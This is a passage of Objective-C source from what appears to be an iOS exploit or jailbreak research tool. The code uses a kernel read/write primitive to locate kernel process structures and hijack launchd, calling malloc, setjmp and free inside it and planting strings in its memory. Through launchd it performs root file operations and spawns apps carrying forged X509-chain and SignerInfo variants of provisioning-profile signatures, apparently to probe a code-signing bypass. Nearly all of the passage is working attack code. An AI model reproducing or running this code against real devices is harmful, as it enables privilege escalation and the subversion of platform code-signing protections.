    KPXT4Out(report, @"Found %lu X509 chain signature edges to mutate (non-signer edges first)", (unsigned long)pairs.count);

    NSMutableArray<NSDictionary *> *runPlan = [NSMutableArray array];
    [runPlan addObject:@{ @"label": @"baseline-orig-profile", @"kind": @"BASELINE", @"trigger": @(NO), @"cms": origCMS }];
    for (NSUInteger pi = 0; pi < pairs.count; pi++) {
        NSUInteger i = [pairs[pi][0] unsignedIntegerValue];
        NSUInteger j = [pairs[pi][1] unsignedIntegerValue];
        NSDictionary *ci = certDicts[i];
        NSDictionary *cj = certDicts[j];
        int cjCk = [cj[@"ck"] intValue];
        const char *qTag = cjCk == 1 ? "q256" : (cjCk == 2 ? "q384" : "q521");
        for (int p = 0; p < 2; p++) {
            BOOL isTrig = (p == 1);
            NSData *clone = KPXT4CloneCertWithWindowSig(ci, cjCk, isTrig);
            if (!clone) {
                KPXT4Out(report, @"clone build FAILED for pair i=%lu j=%lu", (unsigned long)i, (unsigned long)j);
                continue;
            }
            NSDictionary *clonedCi = KPXT4ExtractCertDict(clone);
            BOOL cloneOK = (clonedCi != nil) &&
                           [clonedCi[@"tbs"] isEqualToData:ci[@"tbs"]] &&
                           [clonedCi[@"sigAlg"] isEqualToData:ci[@"sigAlg"]];
            NSMutableArray<NSData *> *full = [genuineCerts mutableCopy];
            full[i] = clone;
            NSData *cms = KPXTBuildCMSWithCertList(origCMS, full);
            NSUInteger cnt = cms ? KPXTCountCertsInCMS(cms) : 0;
            NSMutableArray<NSData *> *backCerts = nil;
            NSString *backUUID = nil;
            NSData *backE = nil;
            BOOL backOK = cms ? KPXTExtractGenuineCertsAndUUID(cms, &backCerts, &backUUID, &backE) : NO;
            BOOL eSame = backOK && [backE isEqualToData:eContent];
            NSString *label = [NSString stringWithFormat:@"x509-c%luby-c%lu-%s-%@",
                               (unsigned long)i, (unsigned long)j, qTag, isTrig ? @"TRIG" : @"SAFE"];
            if (!cloneOK || !cms || cnt != genuineCerts.count || !eSame) {
                KPXT4Out(report, @"DER self-check FAILED for %@ cloneOK=%d cnt=%lu eSame=%d — skipping",
                         label, cloneOK, (unsigned long)cnt, eSame);
                continue;
            }
            [runPlan addObject:@{
                @"label": label, @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"trigger": @(isTrig), @"cms": cms, @"ci": @(i), @"cj": @(j),
            }];
        }
    }
    // v4.1 SignerInfo ECDSA variants (proper ecdsa-with-SHA256 OID, SHA-256 digest OID, matching sid, original eContent/signedAttrs)
    NSData *siCSafe = KPXTBlob(kXT_CERT_S_SAFE, sizeof(kXT_CERT_S_SAFE));
    NSData *siSTrig = KPXTBlob(kXT_CERT_S_TRIG, sizeof(kXT_CERT_S_TRIG));
    NSData *siMSafe = KPXTBlob(kXT_CERT_M_SAFE, sizeof(kXT_CERT_M_SAFE));
    NSData *siMTrig = KPXTBlob(kXT_CERT_M_TRIG, sizeof(kXT_CERT_M_TRIG));
    NSArray<NSArray<NSData *> *> *siPairsSpec = @[
        @[siCSafe, siSTrig, @"cS"],
        @[siMSafe, siMTrig, @"cM"],
    ];
    NSUInteger siVariantCount = 0;
    for (NSArray *sp in siPairsSpec) {
        NSData *safeC = sp[0], *trigC = sp[1];
        NSString *tag = sp[2];
        for (int p = 0; p < 2; p++) {
            BOOL isTrig = (p == 1);
            NSData *useC = isTrig ? trigC : safeC;
            NSData *cms = KPXT4BuildSIVariantCMS(origCMS, useC, isTrig);
            NSString *label = [NSString stringWithFormat:@"si-ec-%@-%@", tag, isTrig ? @"TRIG" : @"SAFE"];
            if (!cms || KPXTCountCertsInCMS(cms) != genuineCerts.count + 1) {
                KPXT4Out(report, @"SI DER self-check FAILED for %@ — skipping", label);
                continue;
            }
            NSMutableArray<NSData *> *backG = nil;
            NSData *backE = nil;
            if (!KPXTExtractGenuineCertsAndUUID(cms, &backG, nil, &backE) || ![backE isEqualToData:eContent]) {
                KPXT4Out(report, @"SI eContent self-check FAILED for %@ — skipping", label);
                continue;
            }
            [runPlan addObject:@{
                @"label": label, @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"trigger": @(isTrig), @"cms": cms,
            }];
            siVariantCount++;
        }
    }
    KPXT4Out(report, @"Prepared %lu total runs: baseline=1 x509Edges=%lu (x509Variants=%lu) siSignerInfoVariants=%lu (txm4-si1 marker)",
             (unsigned long)runPlan.count, (unsigned long)pairs.count,
             (unsigned long)(runPlan.count - 1 - siVariantCount), (unsigned long)siVariantCount);

    // Local staging files for fast launchd cp (no KPRPlantBytes on 15KB blobs!)
    NSString *tmpCmsLocal = [docsDir stringByAppendingPathComponent:@"txm4_stage_cms.bin"];
    NSString *tmpInfoLocal = [docsDir stringByAppendingPathComponent:@"txm4_stage_info.plist"];

    // v5: bulk KRW session held open for whole module lifetime (KPR transport needs it; non-bulk single ANE reads fail with 'no ANE resources').
    int quiesceSt = krw_transport_quiesce(10000);
    BOOL bulkActive = KPS3BeginBulkSession(report);
    KPXT4Out(report, @"KRW bulk session begin: quiesce=%d bulkActive=%d (marker=%s)", quiesceSt, bulkActive, "txm5-v1");
    @try {
        if (!bulkActive) {
            KPXT4Out(report, @"VERDICT: BULK_KRW_BEGIN_FAIL (tap KRW (Terminus) again then rerun module)");
            self.statusSummary = @"Bulk KRW session begin failed";
            return report;
        }
        KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    uint64_t roStart = 0, roEnd = 0;
    KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
    KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
    KPRSetROZoneBounds(roStart, roEnd);

    uint64_t selfProc = 0, launchdProc = 0;
    uint64_t selfTask = 0, launchdTask = 0;
    BOOL procPreflightOK = NO;
    uint32_t lPid = 0;
    for (int attempt = 0; attempt < 3 && !procPreflightOK; attempt++) {
        selfProc = KPFindSelfProc24A446(slide, report);
        selfTask = selfProc ? (selfProc + KP24A446ProcTaskOffset) : 0;
        uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
        uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
        launchdProc = KPS3FindProcByPid24A446(1, slide, report);
        launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
        lPid = 0;
        if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
        uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
        BOOL lOk = (lProcRO && KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) == launchdTask);
        procPreflightOK = (launchdProc && lPid == 1 && lOk && selfTask && prTask == selfTask);
        if (!procPreflightOK) {
            usleep(300000);
        } else {
            (void)prTask;
        }
    }
    KPXT4Out(report, @"proc preflight: selfProc=0x%llx launchdProc=0x%llx lPid=%u ok=%d",
             (unsigned long long)selfProc, (unsigned long long)launchdProc, lPid, procPreflightOK);
    if (!procPreflightOK) {
        KPXT4Out(report, @"VERDICT: PREFLIGHT_PROC_LAYOUT_FAIL");
        self.statusSummary = @"Process preflight failed";
        return report;
    }

    uint64_t localScrSlide = KPRLocalSharedCacheSlide();
    uint32_t taskSharedOff = 0;
    if (localScrSlide && localScrSlide < 0x100000000ULL) {
        uint32_t fastScr = 0;
        if (KPRRead32(selfTask + 0x644, &fastScr) && fastScr == (uint32_t)localScrSlide) {
            taskSharedOff = 0x644;
        } else {
            uint8_t blob[0x200];
            if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                    uint32_t v = 0;
                    memcpy(&v, blob + o, 4);
                    if (v == (uint32_t)localScrSlide) { taskSharedOff = (uint32_t)(0x500 + o); break; }
                }
            }
        }
    }
    int64_t fnAdjust = 0;
    if (taskSharedOff && localScrSlide) {
        uint32_t tScr = 0;
        if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0 &&
            tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
            fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
        }
    }

    BOOL lsStarted = NO;
    KPRSession ls;
    memset(&ls, 0, sizeof(ls));
    uint64_t lbuf = 0;
    uint64_t lbufBytes = 0x100000; // 1 MB in launchd — covers all offsets disjointly
    int64_t ldFnAdjust = fnAdjust;

    NSUInteger baselineOKCount = 0, safeCompleted = 0, trigCompleted = 0, ldSpawnOKRuns = 0;
    BOOL ldBroken = NO;
    NSString *selectedWorkRoot = nil;

    @try {
        NSString *ldVerdict = nil, *ldSummary = nil;
        NSMutableString *srep = [[NSMutableString alloc] init];
        if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                    srep, "txm4-ld", &ldVerdict, &ldSummary)) {
            lsStarted = ls.active;
            KPXT4Out(report, @"launchd session start failed: %@ %@ — aborting cleanly", ldVerdict, ldSummary);
            KPXT4Out(report, @"VERDICT: LAUNCHD_SESSION_START_FAIL");
            self.statusSummary = @"launchd session start fail";
            return report;
        }
        lsStarted = YES;
        KPXT4Out(report, @"launchd session started thread=0x%llx (sequential, zero KRW in run loop)", (unsigned long long)ls.thread);

        uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
        uint64_t ma[1] = { lbufBytes };
        uint64_t lbufRaw = 0;
        if (!KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbufRaw, srep, "txm4.malloc") ||
            !KPRIsPlausibleUserPtr(lbufRaw)) {
            KPXT4Out(report, @"launchd malloc(1MB) failed");
            KPXT4Out(report, @"VERDICT: LAUNCHD_MALLOC_FAIL");
            return report;
        }
        lbuf = lbufRaw;
        uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
        if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
        if (!setjmpFn) {
            KPXT4Out(report, @"setjmp fn resolve failed");
            KPXT4Out(report, @"VERDICT: SETJMP_FAIL");
            return report;
        }

        // Disjoint offsets inside lbuf (size 0x100000):
        //   workBase for KPRLaunchdSpawnAndCapture = lbuf + 0x0000 (uses <0x1000)
        //   pathAddr for exec path = lbuf + 0x8000
        //   childArgAddr ("--child-probe") = lbuf + 0x9000
        //   KPXTLd ctx.bufBase = lbuf + 0x20000 (its slots +0x10000, +0x11000, data +0x12000..+0x22000 -> lbuf+0x30000..0x42000)
        uint64_t pathAddr = lbuf + 0x8000;
        uint64_t childArgAddr = lbuf + 0x9000;
        if (!KPRPlantString(&ls, setjmpFn, childArgAddr, "--child-probe", report, "txm4.childarg")) {
            KPXT4Out(report, @"plant --child-probe failed");
            KPXT4Out(report, @"VERDICT: PLANT_ARG_FAIL");
            return report;
        }

        KPXTLd ldCtx;
        memset(&ldCtx, 0, sizeof(ldCtx));
        ldCtx.s = &ls;
        ldCtx.fnAdjust = fnAdjust;
        ldCtx.bufBase = lbuf + 0x20000;
        ldCtx.setjmpFn = setjmpFn;
        ldCtx.openFn = KPXT_LdFn(&ldCtx, "open");
        ldCtx.closeFn = KPXT_LdFn(&ldCtx, "close");
        ldCtx.readFn = KPXT_LdFn(&ldCtx, "read");
        ldCtx.writeFn = KPXT_LdFn(&ldCtx, "write");
        ldCtx.mkdirFn = KPXT_LdFn(&ldCtx, "mkdir");
        ldCtx.chmodFn = KPXT_LdFn(&ldCtx, "chmod");
        ldCtx.killFn = KPXT_LdFn(&ldCtx, "kill");
        ldCtx.accessFn = KPXT_LdFn(&ldCtx, "access");

        // Prepare Info.plist into launchd-readable local staging path once (atomic write closed before launchd reads)
        [infoData writeToFile:tmpInfoLocal atomically:YES];

        // Preflight candidate base directories via launchd root file ops + baseline original profile spawn.
        NSString *candA = [NSString stringWithFormat:@"/var/tmp/txmv4_%d", getpid()];
        NSString *candB = [bundlePath stringByAppendingPathComponent:@"txmv4_runs"];
        NSArray<NSString *> *cands = @[ candA, candB ];

        for (NSUInteger ciIdx = 0; ciIdx < cands.count && !selectedWorkRoot; ciIdx++) {
            NSString *baseDir = cands[ciIdx];
            KPXT4SetDurableStage([NSString stringWithFormat:@"preflight_base baseDir=%@", baseDir]);
            NSMutableString *ioRep = [[NSMutableString alloc] init];
            BOOL mkB = KPXT_LdMkdirChmod(&ldCtx, baseDir, 0755, ioRep);
            KPXT4Out(report, @"[preflight] mkdir %@ -> %d", baseDir, mkB);
            if (!mkB) continue;

            // Copy base executable once to baseDir/_base_exec (or link directly if same volume)
            NSString *baseExec = [baseDir stringByAppendingPathComponent:@"_base_exec"];
            KPXT4_LdUnlink(&ldCtx, baseExec, ioRep);
            BOOL baseLinkOK = KPXT4_LdLink(&ldCtx, srcExecPath, baseExec, ioRep);
            BOOL baseExecOK = baseLinkOK;
            if (!baseExecOK) {
                KPXT4Out(report, @"[preflight] direct link to _base_exec failed on %@ — copying once via launchd read/write", baseDir);
                baseExecOK = KPXT_LdCopyDataFile(&ldCtx, srcExecPath, baseExec, srcExecSize, ioRep);
            }
            KPXT4Out(report, @"[preflight] baseExec on %@ ok=%d (directLink=%d size=%lu)",
                     baseDir, baseExecOK, baseLinkOK, (unsigned long)srcExecSize);
            if (!baseExecOK) continue;

            NSString *pDir = [baseDir stringByAppendingPathComponent:@"Pre.app"];
            KPXT_LdMkdirChmod(&ldCtx, pDir, 0755, ioRep);
            NSString *pExec = [pDir stringByAppendingPathComponent:execName];
            NSString *pProv = [pDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
            NSString *pInfo = [pDir stringByAppendingPathComponent:@"Info.plist"];
            KPXT4_LdUnlink(&ldCtx, pExec, ioRep);
            BOOL peLink = KPXT4_LdLink(&ldCtx, baseExec, pExec, ioRep);
            if (!peLink) peLink = KPXT_LdCopyDataFile(&ldCtx, srcExecPath, pExec, srcExecSize, ioRep);

            [origCMS writeToFile:tmpCmsLocal atomically:YES];
            BOOL wp = KPXT_LdCopyDataFile(&ldCtx, tmpCmsLocal, pProv, origCMS.length, ioRep);
            BOOL wi = KPXT_LdCopyDataFile(&ldCtx, tmpInfoLocal, pInfo, infoData.length, ioRep);
            KPXT4_LdChmod(&ldCtx, pExec, 0755, ioRep);
            KPXT4Out(report, @"[preflight] Pre.app file setup on %@ exec=%d prov=%d info=%d", baseDir, peLink, wp, wi);
            if (!(peLink && wp && wi)) continue;

            KPXT4SetDurableStage([NSString stringWithFormat:@"preflight_spawn baseDir=%@", baseDir]);
            BOOL plantedPath = KPRPlantString(&ls, setjmpFn, pathAddr, pExec.UTF8String, report, "txm4.pf_path");
            if (!plantedPath) continue;
            KPRSpawnResult sr = (KPRSpawnResult){0};
            sr.spawnRet = -999;
            NSMutableString *wrep = [[NSMutableString alloc] init];
            uint64_t extraArgs[1] = { childArgAddr };
            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf, pathAddr, extraArgs, 1,
                                      docsDir, [NSString stringWithFormat:@"pf%lu", (unsigned long)ciIdx],
                                      1500, YES, &sr, wrep);
            KPXT4Out(report, @"[preflight] BASELINE orig-profile launchd spawn on %@: called=%d ret=%d pid=%d wait=%d st=0x%x running=%d havePending=%d",
                     baseDir, sr.called, sr.spawnRet, (int)sr.childPid, sr.haveWait,
                     (unsigned int)(sr.waitStatus & 0xffff), sr.stillRunning, ls.havePending);
            if (!sr.called || !ls.havePending) {
                ldBroken = YES;
                KPXT4Out(report, @"[preflight] RemoteCall session anomaly during preflight on %@ — stopping", baseDir);
                break;
            }
            if (sr.spawnRet == 0) {
                selectedWorkRoot = baseDir;
                baselineOKCount++;
            }
        }

        if (!selectedWorkRoot) {
            KPXT4Out(report, @"VERDICT: PREFLIGHT_NO_EXECUTABLE_BASEDIR (baseline original-profile spawn did not return ret=0 in any candidate dir; see preflight ret codes above)");
            self.statusSummary = @"No executable base dir (baseline spawn ret!=0)";
            KPXT4SetDurableStage(@"failed_preflight_no_exec_basedir");
            return report;
        }

        KPXT4Out(report, @"SELECTED WORK ROOT: %@ (baseline original profile spawn ret=0 proven)", selectedWorkRoot);
        KPXT4SetDurableStage([NSString stringWithFormat:@"workroot_selected %@", selectedWorkRoot]);

        // Reuse _base_exec in selectedWorkRoot (already created & valid). Ensure it exists; recreate if needed.
        NSString *baseExec = [selectedWorkRoot stringByAppendingPathComponent:@"_base_exec"];
        NSMutableString *ioRep = [[NSMutableString alloc] init];

        for (NSUInteger ri = 0; ri < runPlan.count; ri++) {
            if (ldBroken) break;
            NSDictionary *item = runPlan[ri];
            NSString *label = item[@"label"];
            BOOL isTrig = [item[@"trigger"] boolValue];
            NSData *cms = item[@"cms"];
            NSString *kind = item[@"kind"];

            KPXT4SetDurableStage([NSString stringWithFormat:@"prep label=%@ idx=%lu/%lu", label, (unsigned long)ri, (unsigned long)runPlan.count]);

            NSString *bDir = [selectedWorkRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"R%lu.app", (unsigned long)ri]];
            KPXT_LdMkdirChmod(&ldCtx, bDir, 0755, ioRep);
            NSString *execPath = [bDir stringByAppendingPathComponent:execName];
            NSString *pPath = [bDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
            NSString *iPath = [bDir stringByAppendingPathComponent:@"Info.plist"];

            KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
            BOOL execOK = KPXT4_LdLink(&ldCtx, baseExec, execPath, ioRep);
            if (!execOK) execOK = KPXT_LdCopyDataFile(&ldCtx, srcExecPath, execPath, srcExecSize, ioRep);

            [cms writeToFile:tmpCmsLocal atomically:YES];
            BOOL provOK = KPXT_LdCopyDataFile(&ldCtx, tmpCmsLocal, pPath, cms.length, ioRep);
            BOOL infoOK = KPXT_LdCopyDataFile(&ldCtx, tmpInfoLocal, iPath, infoData.length, ioRep);
            KPXT4_LdChmod(&ldCtx, execPath, 0755, ioRep);
            KPXT4_LdChmod(&ldCtx, pPath, 0644, ioRep);
            KPXT4_LdChmod(&ldCtx, iPath, 0644, ioRep);

            if (!(execOK && provOK && infoOK)) {
                KPXT4Out(report, @"[%@] launchd file setup failed exec=%d prov=%d info=%d — skipping spawn", label, execOK, provOK, infoOK);
                continue;
            }

            KPXT4Out(report, @"[%@] launchd file setup OK (provLen=%lu baseDir=%@)", label, (unsigned long)cms.length, selectedWorkRoot);

            KPXT4SetDurableStage([NSString stringWithFormat:@"ld_spawn_call label=%@ kind=%@ (TXM_RISK_%@ profLen=%lu)",
                                  label, kind, isTrig ? @"TRIGGER" : @"SAFE_NONTRIG", (unsigned long)cms.length]);
            KPXT4WriteTraceSync([NSString stringWithFormat:@"ABOUT_TO_LD_SPAWN %@ kind=%@ cmsLen=%lu path=%@", label, kind, (unsigned long)cms.length, execPath]);

            BOOL planted = KPRPlantString(&ls, setjmpFn, pathAddr, execPath.UTF8String, report, "txm4.exec_path");
            if (!planted) {
                KPXT4Out(report, @"[%@] plant execPath failed — disabling further spawns", label);
                ldBroken = YES;
                break;
            }
            KPRSpawnResult sr = (KPRSpawnResult){0};
            sr.spawnRet = -999;
            NSMutableString *wrep = [[NSMutableString alloc] init];
            uint64_t extraArgs[1] = { childArgAddr };
            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf, pathAddr, extraArgs, 1,
                                      docsDir, [NSString stringWithFormat:@"r%lu", (unsigned long)ri],
                                      1500, YES, &sr, wrep);
            KPXT4Out(report, @"[%@] launchd posix_spawn: called=%d ret=%d pid=%d wait=%d st=0x%x running=%d havePending=%d",
                     label, sr.called, sr.spawnRet, (int)sr.childPid, sr.haveWait,
                     (unsigned int)(sr.waitStatus & 0xffff), sr.stillRunning, ls.havePending);
            if (sr.spawnRet == 0) ldSpawnOKRuns++;
            if ([kind isEqualToString:@"BASELINE"] && sr.spawnRet == 0) baselineOKCount++;
            if (isTrig) trigCompleted++; else safeCompleted++;

            KPXT4SetDurableStage([NSString stringWithFormat:@"post_spawn_check label=%@", label]);
            if (!sr.called || !ls.havePending) {
                ldBroken = YES;
                KPXT4Out(report, @"[%@] launchd RemoteCall pending/call anomaly — stopping loop for clean restore", label);
            }
        }

        NSString *finalVerdict = nil;
        if (!ldBroken && trigCompleted > 0) {
            finalVerdict = @"V4_SEQUENTIAL_X509_CHAIN_TEST_COMPLETE_NO_REBOOT";
        } else if (ldBroken) {
            finalVerdict = @"V4_SESSION_OR_LINK_BROKEN_STOPPED";
        } else {
            finalVerdict = @"V4_INCOMPLETE_RUNS";
        }
        self.statusSummary = [NSString stringWithFormat:@"safe=%lu trig=%lu ldSpawnOK=%lu broken=%d",
                              (unsigned long)safeCompleted, (unsigned long)trigCompleted,
                              (unsigned long)ldSpawnOKRuns, ldBroken];
        self.lastRunPassed = NO;
        KPXT4Out(report, @"Summary: baselineOK=%lu safeCompleted=%lu trigCompleted=%lu ldSpawnOK=%lu ldBroken=%d",
                 (unsigned long)baselineOKCount, (unsigned long)safeCompleted, (unsigned long)trigCompleted,
                 (unsigned long)ldSpawnOKRuns, ldBroken);
        KPXT4Out(report, @"VERDICT: %@", finalVerdict);
        [KPLog.shared clearBreadcrumb];
        KPXT4SetDurableStage([NSString stringWithFormat:@"module_completed verdict=%@", finalVerdict]);
        return report;
    } @finally {
        if (lsStarted && ls.active) {
            if (lbuf && ls.havePending) {
                uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), ldFnAdjust);
                uint64_t fa[1] = { lbuf };
                uint64_t fr = 0;
                NSMutableString *frep = [[NSMutableString alloc] init];
                KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, frep, "txm4.free");
                lbuf = 0;
            }
            NSMutableString *srep2 = [[NSMutableString alloc] init];
            BOOL clean = KPRSessionStop(&ls, srep2, "txm4-ld");
            lsStarted = NO;
            KPXT4Out(report, @"launchd session stop restore: clean=%d (guardRestored inside helper)", clean);
        }
        unlink(tmpCmsLocal.fileSystemRepresentation);
    }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }
}

@end
